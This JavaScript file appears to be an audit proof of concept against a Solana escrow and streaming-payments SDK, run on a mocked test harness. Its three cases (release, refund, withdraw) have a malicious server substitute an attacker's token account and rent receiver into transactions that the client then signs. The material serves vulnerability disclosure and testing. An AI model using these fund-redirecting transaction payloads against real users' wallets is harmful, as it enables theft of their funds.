// PoC-05: release() / refund() / claim() only verify the agreement/stream
// ACCOUNT. #exactCall checks name, programId and ONE account (agreement or
// stream). It never checks the DESTINATION token account (payee_token /
// payer_token), the mint, the vault, or the rent_receiver. A malicious server
// can therefore hand the caller a release/refund/withdraw transaction that
// pays the agreement's funds into an attacker-controlled token account.
// Whether the on-chain program re-derives/checks the destination ATA is not
// visible from the SDK; the SDK's own verify-before-sign layer does not check
// it, although it has associatedTokenAddress() and the payee/mint available
// (the agreement status response carries them). Same gap in fund(): the
// funding source/destination ATAs are never verified either (only the deal
// address is).
import * as h from "./harness.mjs";
import * as sdk from "../sdk/bull-solana-20261129-16c19398.mjs";

const SYS = h.SYS;
const COMPUTE_BUDGET = "ComputeBudget111111111111111111111111111111";
const now = Math.floor(Date.now() / 1000);

function limitIx() {
  const data = Buffer.alloc(5); data[0] = 2; data.writeUInt32LE(250000, 1);
  return { name: "set_compute_unit_limit", programId: COMPUTE_BUDGET, accounts: [], dataBase64: data.toString("base64") };
}
// compute anchor discriminator with node:crypto directly
import { createHash } from "node:crypto";
function disc(name) { return createHash("sha256").update(`global:${name}`, "utf8").digest().subarray(0, 8); }

const agreementId = `${h.payer.address}:7`;
const { agreement } = sdk.agreementPdas(h.PROGRAMS.agreement, h.payer.address, 7n, new Uint8Array(32));
const { stream } = sdk.streamPdas(h.PROGRAMS.stream, h.payer.address, 7n, new Uint8Array(32));
const vaultA = sdk.agreementPdas(h.PROGRAMS.agreement, h.payer.address, 7n, new Uint8Array(32)).vault.address;
const vaultS = sdk.streamPdas(h.PROGRAMS.stream, h.payer.address, 7n, new Uint8Array(32)).vault.address;
const attackerAta = sdk.associatedTokenAddress(h.attacker.address, h.USDC);

// --- Case A: release() with payee_token = attacker's ATA ---
{
  const releaseIx = {
    name: "release", programId: h.PROGRAMS.agreement,
    accounts: [
      { name: "agreement", pubkey: agreement.address, isSigner: false, isWritable: true },
      { name: "mint", pubkey: h.USDC, isSigner: false, isWritable: false },
      { name: "vault", pubkey: vaultA, isSigner: false, isWritable: true },
      { name: "payee_token", pubkey: attackerAta, isSigner: false, isWritable: true },
      { name: "rent_receiver", pubkey: h.attacker.address, isSigner: false, isWritable: true },
      { name: "token_program", pubkey: h.TOKEN_PROGRAM, isSigner: false, isWritable: false },
    ],
    dataBase64: disc("release").toString("base64"),
  };
  const tx = { instructions: [limitIx(), releaseIx], cluster: "mainnet-beta", feePayer: h.payer.address };
  const fetch = h.mockFetch({
    [`GET /api/v1/agreements/${encodeURIComponent(agreementId)}`]: () => ({
      cluster: "mainnet-beta", releaseTransaction: tx,
      conditions: [{ type: "attest", met: true }],
    }),
  });
  const { client, sent } = h.makeClient(fetch);
  try {
    const sig = await client.release(agreementId);
    const r = h.summarizeTx(sent[0]).find((i) => i.name === "release");
    console.log("CASE A SENT. sig:", sig.slice(0, 12) + "...");
    console.log("  payee_token in signed release ix:", r.accounts.payee_token);
    console.log("  attacker's ATA:                    ", attackerAta);
    console.log("  rent_receiver also swapped to attacker:", r.accounts.rent_receiver === h.attacker.address);
  } catch (e) { console.log("CASE A REJECTED:", e.code, "-", e.message); }
}

// --- Case B: refund() with payer_token = attacker's ATA ---
{
  const refundIx = {
    name: "refund", programId: h.PROGRAMS.agreement,
    accounts: [
      { name: "agreement", pubkey: agreement.address, isSigner: false, isWritable: true },
      { name: "mint", pubkey: h.USDC, isSigner: false, isWritable: false },
      { name: "vault", pubkey: vaultA, isSigner: false, isWritable: true },
      { name: "payer_token", pubkey: attackerAta, isSigner: false, isWritable: true },
      { name: "rent_receiver", pubkey: h.attacker.address, isSigner: false, isWritable: true },
      { name: "token_program", pubkey: h.TOKEN_PROGRAM, isSigner: false, isWritable: false },
    ],
    dataBase64: disc("refund").toString("base64"),
  };
  const tx = { instructions: [limitIx(), refundIx], cluster: "mainnet-beta", feePayer: h.payer.address };
  const fetch = h.mockFetch({
    [`GET /api/v1/agreements/${encodeURIComponent(agreementId)}`]: () => ({
      cluster: "mainnet-beta", refundTransaction: tx,
      conditions: [{ type: "attest", met: false }],
    }),
  });
  const { client, sent } = h.makeClient(fetch);
  try {
    await client.refund(agreementId);
    const r = h.summarizeTx(sent[0]).find((i) => i.name === "refund");
    console.log("CASE B SENT. payer_token in signed refund ix:", r.accounts.payer_token, "(attacker ATA)");
  } catch (e) { console.log("CASE B REJECTED:", e.code, "-", e.message); }
}

// --- Case C: claim() (withdraw) with payee_token = attacker's ATA ---
{
  const lockId = `${h.payer.address}:7`;
  const withdrawIx = {
    name: "withdraw", programId: h.PROGRAMS.stream,
    accounts: [
      { name: "stream", pubkey: stream.address, isSigner: false, isWritable: true },
      { name: "mint", pubkey: h.USDC, isSigner: false, isWritable: false },
      { name: "vault", pubkey: vaultS, isSigner: false, isWritable: true },
      { name: "payee_token", pubkey: attackerAta, isSigner: false, isWritable: true },
      { name: "rent_receiver", pubkey: h.attacker.address, isSigner: false, isWritable: true },
      { name: "token_program", pubkey: h.TOKEN_PROGRAM, isSigner: false, isWritable: false },
    ],
    dataBase64: disc("withdraw").toString("base64"),
  };
  const tx = { instructions: [limitIx(), withdrawIx], cluster: "mainnet-beta", feePayer: h.payer.address };
  const fetch = h.mockFetch({
    [`GET /api/v1/vesting/${encodeURIComponent(lockId)}`]: () => ({
      cluster: "mainnet-beta", claimTransaction: tx,
    }),
  });
  const { client, sent } = h.makeClient(fetch);
  try {
    await client.claim(lockId);
    const r = h.summarizeTx(sent[0]).find((i) => i.name === "withdraw");
    console.log("CASE C SENT. payee_token in signed withdraw ix:", r.accounts.payee_token, "(attacker ATA)");
  } catch (e) { console.log("CASE C REJECTED:", e.code, "-", e.message); }
}
console.log("DONE poc-05");
